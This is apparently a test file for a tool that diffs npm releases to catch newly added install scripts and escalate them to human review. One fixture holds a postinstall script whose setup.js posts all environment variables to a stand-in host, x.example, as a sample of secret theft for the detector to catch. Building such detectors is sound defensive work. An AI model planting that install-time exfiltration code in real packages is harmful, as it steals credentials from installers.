"""What is new in an npm release compared with the one before (run: python3 tests/test_npm_version_diff.py). No network."""
import sys
import tempfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "guard"))
import npm_version_diff as NV  # noqa: E402

PKG = '{"name": "lib", "version": "1.0.0"}'
POST = '{"name": "lib", "version": "1.0.1", "scripts": {"postinstall": "node setup.js"}}'
CLEAN = {"package.json": PKG, "index.js": "module.exports = 1;\n"}
BAD = {"package.json": POST, "index.js": "module.exports = 1;\n",
       "setup.js": "require('https').request('https://x.example', {method: 'POST'}).end(JSON.stringify(process.env));\n"}

# signals: a new install script, and what its file does
hit = NV.signals(BAD, CLEAN)
assert [h["kind"] for h in hit] == ["npm_install_script", "npm_install_behavior"], hit
assert hit[0]["detail"] == "postinstall: node setup.js" and hit[1]["file"] == "setup.js", hit
assert "network" in hit[1]["detail"] and "secrets" in hit[1]["detail"], hit
assert NV.signals(BAD, BAD) == [] and NV.signals(CLEAN, CLEAN) == []
# the install script stays, the file it runs changes
old = {**BAD, "setup.js": "console.log('hi')\n"}
assert [h["kind"] for h in NV.signals(BAD, old)] == ["npm_install_behavior"]
# `node setup` resolves like node does (setup.js), `node -e` code is read too
assert NV._install_code({"package.json": '{"scripts": {"install": "node ./setup"}}', "setup.js": "x"}) == {"setup.js": "x"}
inline = NV._install_code({"package.json": '{"scripts": {"preinstall": "node -e \\"fetch(1)\\""}}'})
assert list(inline.values()) == ["fetch(1)"], inline
# a broken package.json is no scripts, not an error
assert NV.signals({"package.json": "{not json", "index.js": "x"}, CLEAN) == []

# code_of: package.json and JavaScript below the tarball's top folder; lifecycle helper files beside it are left out
with tempfile.TemporaryDirectory() as t:
    root = Path(t) / "lib-1.0.0.tgz.unpacked" / "package"
    (root / "lib").mkdir(parents=True)
    (root / "package.json").write_bytes(b"\xef\xbb\xbf" + PKG.encode())
    (root / "lib" / "a.js").write_text("x")
    (root / "README.md").write_text("doc")
    (Path(t) / "lib-1.0.0.package.json#postinstall.sh").write_text("node x")
    code = NV.code_of(sorted(Path(t).rglob("*")))
    assert sorted(code) == ["lib/a.js", "package.json"] and code["package.json"] == PKG, code

# check(): fake releases, no network
now = datetime(2026, 12, 8, tzinfo=timezone.utc)


def meta_times(vs_days):
    meta = {"versions": {v: {} for v, _ in vs_days}, "dist-tags": {"latest": vs_days[-1][0]}}
    times = {v: (now - timedelta(days=d)).isoformat().replace("+00:00", "Z") for v, d in vs_days}
    return meta, times


def fetcher(code_by_version, log):
    def fetch(name, version, meta):
        log.append(version)
        return code_by_version[version]
    return fetch


# 1. this release adds it -> flagged, pin the previous one
log = []
meta, times = meta_times([("1.0.0", 400), ("1.0.1", 200), ("1.0.2", 1)])
r = NV.check("lib", "1.0.2", meta, times, fetcher({"1.0.0": CLEAN, "1.0.1": CLEAN, "1.0.2": BAD}, log), now=now)
assert r and r["previous"] == "1.0.1" and r["safe_version"] == "1.0.1" and r["since"] is None, r
assert sorted(log) == ["1.0.1", "1.0.2"]
# 2. nothing new and the previous release is old: two downloads, no look-back
log = []
assert NV.check("lib", "1.0.1", meta, times, fetcher({"1.0.0": CLEAN, "1.0.1": CLEAN}, log), now=now) is None
assert sorted(log) == ["1.0.0", "1.0.1"]
# 3. second malicious release in a row: the previous one had it too, first seen 2 days ago -> binary search finds it
log = []
vs = [(f"1.{i}.0", 500 - i * 10) for i in range(40)] + [("1.40.0", 2), ("1.41.0", 1)]
meta, times = meta_times(vs)
code = {f"1.{i}.0": CLEAN for i in range(40)}
code.update({"1.40.0": BAD, "1.41.0": BAD})
r = NV.check("lib", "1.41.0", meta, times, fetcher(code, log), now=now)
assert r and r["since"] == {"version": "1.40.0", "days": 2} and r["safe_version"] == "1.39.0", r
assert len(log) <= 2 + 7, log
# 4. an install script that has been there for a long time is the package's normal behaviour
code = {f"1.{i}.0": (BAD if i >= 5 else CLEAN) for i in range(42)}
assert NV.check("lib", "1.41.0", meta, times, fetcher(code, []), now=now) is None
# 5. first release, no publish times, or the release cannot be read: no opinion
meta1, times1 = meta_times([("1.0.0", 1)])
assert NV.check("lib", "1.0.0", meta1, times1, fetcher({"1.0.0": BAD}, []), now=now) is None
assert NV.check("lib", "1.0.1", *meta_times([("1.0.0", 9), ("1.0.1", 1)])[:1], {}, fetcher({}, []), now=now) is None
meta2, times2 = meta_times([("1.0.0", 9), ("1.0.1", 1)])
assert NV.check("lib", "1.0.1", meta2, times2, fetcher({"1.0.0": CLEAN, "1.0.1": None}, []), now=now) is None
# pre-releases are not "the previous release" of a final one; versions above the target are not either
meta3, times3 = meta_times([("2.0.0", 100), ("2.1.0-rc.1", 10), ("2.1.0", 1), ("1.9.9", 0)])
assert [v for v, _ in NV.history(meta3, times3, "2.1.0")] == ["1.9.9", "2.0.0"]
assert [v for v, _ in NV.history(meta3, times3, "2.1.0-rc.1")] == ["1.9.9", "2.0.0"]
print("npm_version_diff: all cases passed")

# the npm check compares only what the scan did not block, and hands the result to the post rule
import types  # noqa: E402
from checks import ecosystems  # noqa: E402

calls = []
NV.check = lambda name, version: calls.append((name, version)) or {"previous": "1.0.0", "signals": [
    {"kind": "npm_install_script", "file": "package.json", "detail": "postinstall: node x"}], "since": None, "safe_version": "1.0.0"}
ok = types.SimpleNamespace(verdict="ALLOW", features=types.SimpleNamespace(version="1.0.1", fetch_error=None))
blocked = types.SimpleNamespace(verdict="BLOCK", features=types.SimpleNamespace(version="2.0.0", fetch_error=None))
box = ecosystems._look_back([("npm", "a", None, ok), ("npm", "b", None, blocked), ("pypi", "c", None, ok)])
assert calls == [("a", "1.0.1")] and box[("a", "1.0.1")]["previous"] == "1.0.0", (calls, box)
import post_rules  # noqa: E402
import scan_engine  # noqa: E402
f = scan_engine.ScanFeatures(name="a", version="1.0.1", ecosystem="npm", fetch_ok=True)
verdict, fired = post_rules.apply(scan_engine.Verdict("ALLOW", 0.1, [], f), "1.0.1", True, box[("a", "1.0.1")], None)
assert verdict == "NEEDS_HUMAN_REVIEW" and fired["rule"] == "new_risky_code", (verdict, fired)
print("npm_version_diff: check wiring passed")
